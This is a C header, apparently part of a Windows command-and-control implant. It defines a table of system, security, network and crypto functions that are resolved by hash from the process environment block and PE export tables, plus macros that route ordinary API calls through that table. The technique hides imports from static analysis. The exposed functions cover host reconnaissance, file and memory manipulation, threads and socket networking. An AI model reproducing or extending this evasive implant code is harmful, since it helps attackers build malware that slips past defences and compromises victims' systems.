#ifndef C2_WINDOWS_API_H
#define C2_WINDOWS_API_H

/*
 * api.h — Windows kernel32, advapi32, iphlpapi, ws2_32 and bcrypt entry points
 * resolved from the PEB and PE export tables.
 */

#define WIN32_LEAN_AND_MEAN

// clang-format off
#include <winsock2.h>
#include <windows.h>
#include <iphlpapi.h>
#include <ws2tcpip.h>
#include <bcrypt.h>
// clang-format on

#include "api_hash.h"
#include "api_registry.h"

typedef struct c2_win_api {
#define C2_API_FIELD(name, field, hash) __typeof__(name) *field;
  C2_KERNEL32_APIS(C2_API_FIELD)
  C2_ADVAPI32_APIS(C2_API_FIELD)
  C2_IPHLPAPI_APIS(C2_API_FIELD)
  C2_WS2_32_APIS(C2_API_FIELD)
  C2_BCRYPT_APIS(C2_API_FIELD)
#undef C2_API_FIELD
} c2_win_api;

extern c2_win_api c2_wa;

/* Resolve the table once. Returns 0 on success. */
int c2_win_api_init(void);

#ifndef C2_WIN_API_NO_MACROS
#define GetCommandLineA() c2_wa.get_command_line_a()
#define GetCurrentProcess() c2_wa.get_current_process()
#define GetCurrentProcessId() c2_wa.get_current_process_id()
#define GetLastError() c2_wa.get_last_error()
#define GetTickCount64() c2_wa.get_tick_count64()

#define CloseHandle(...) c2_wa.close_handle(__VA_ARGS__)
#define CreateDirectoryA(...) c2_wa.create_directory_a(__VA_ARGS__)
#define CreateFileA(...) c2_wa.create_file_a(__VA_ARGS__)
#define CreateThread(...) c2_wa.create_thread(__VA_ARGS__)
#define DeleteFileA(...) c2_wa.delete_file_a(__VA_ARGS__)
#define ExitProcess(...) c2_wa.exit_process(__VA_ARGS__)
#define FindClose(...) c2_wa.find_close(__VA_ARGS__)
#define FindFirstFileA(...) c2_wa.find_first_file_a(__VA_ARGS__)
#define FindNextFileA(...) c2_wa.find_next_file_a(__VA_ARGS__)
#define FlushInstructionCache(...) c2_wa.flush_instruction_cache(__VA_ARGS__)
#define GetComputerNameA(...) c2_wa.get_computer_name_a(__VA_ARGS__)
#define GetCurrentDirectoryA(...) c2_wa.get_current_directory_a(__VA_ARGS__)
#define GetEnvironmentVariableA(...)                                           \
  c2_wa.get_environment_variable_a(__VA_ARGS__)
#define GetFileAttributesA(...) c2_wa.get_file_attributes_a(__VA_ARGS__)
#define GetFileInformationByHandle(...)                                        \
  c2_wa.get_file_information_by_handle(__VA_ARGS__)
#define GetFileSizeEx(...) c2_wa.get_file_size_ex(__VA_ARGS__)
#define GetSystemDirectoryA(...) c2_wa.get_system_directory_a(__VA_ARGS__)
#define GetSystemInfo(...) c2_wa.get_system_info(__VA_ARGS__)
#define GetSystemTimeAsFileTime(...)                                           \
  c2_wa.get_system_time_as_file_time(__VA_ARGS__)
#define GetTimeZoneInformation(...) c2_wa.get_time_zone_information(__VA_ARGS__)
#define MoveFileExA(...) c2_wa.move_file_ex_a(__VA_ARGS__)
#define MultiByteToWideChar(...) c2_wa.multi_byte_to_wide_char(__VA_ARGS__)
#define ReadFile(...) c2_wa.read_file(__VA_ARGS__)
#define SetCurrentDirectoryA(...) c2_wa.set_current_directory_a(__VA_ARGS__)
#define SetFilePointerEx(...) c2_wa.set_file_pointer_ex(__VA_ARGS__)
#define Sleep(...) c2_wa.sleep(__VA_ARGS__)
#define VirtualAlloc(...) c2_wa.virtual_alloc(__VA_ARGS__)
#define VirtualFree(...) c2_wa.virtual_free(__VA_ARGS__)
#define VirtualProtect(...) c2_wa.virtual_protect(__VA_ARGS__)
#define WaitForSingleObject(...) c2_wa.wait_for_single_object(__VA_ARGS__)
#define WriteFile(...) c2_wa.write_file(__VA_ARGS__)

#define GetUserNameA(...) c2_wa.get_user_name_a(__VA_ARGS__)
#define OpenProcessToken(...) c2_wa.open_process_token(__VA_ARGS__)
#define GetTokenInformation(...) c2_wa.get_token_information(__VA_ARGS__)
#define GetAdaptersAddresses(...) c2_wa.get_adapters_addresses(__VA_ARGS__)

#define WSAStartup(...) c2_wa.wsa_startup(__VA_ARGS__)
#define WSAGetLastError() c2_wa.wsa_get_last_error()
#define closesocket(...) c2_wa.closesocket(__VA_ARGS__)
#define select(...) c2_wa.select(__VA_ARGS__)
#define recv(...) c2_wa.recv(__VA_ARGS__)
#define send(...) c2_wa.send(__VA_ARGS__)
#define shutdown(...) c2_wa.shutdown(__VA_ARGS__)
#define htonl(...) c2_wa.htonl(__VA_ARGS__)
#define inet_ntop(...) c2_wa.inet_ntop(__VA_ARGS__)
#define ioctlsocket(...) c2_wa.ioctlsocket(__VA_ARGS__)
#define setsockopt(...) c2_wa.setsockopt(__VA_ARGS__)
#define getsockopt(...) c2_wa.getsockopt(__VA_ARGS__)
#define socket(...) c2_wa.socket(__VA_ARGS__)
#define connect(...) c2_wa.connect(__VA_ARGS__)
#define getaddrinfo(...) c2_wa.getaddrinfo(__VA_ARGS__)
#define freeaddrinfo(...) c2_wa.freeaddrinfo(__VA_ARGS__)
#define BCryptGenRandom(...) c2_wa.bcrypt_gen_random(__VA_ARGS__)
#endif

#endif
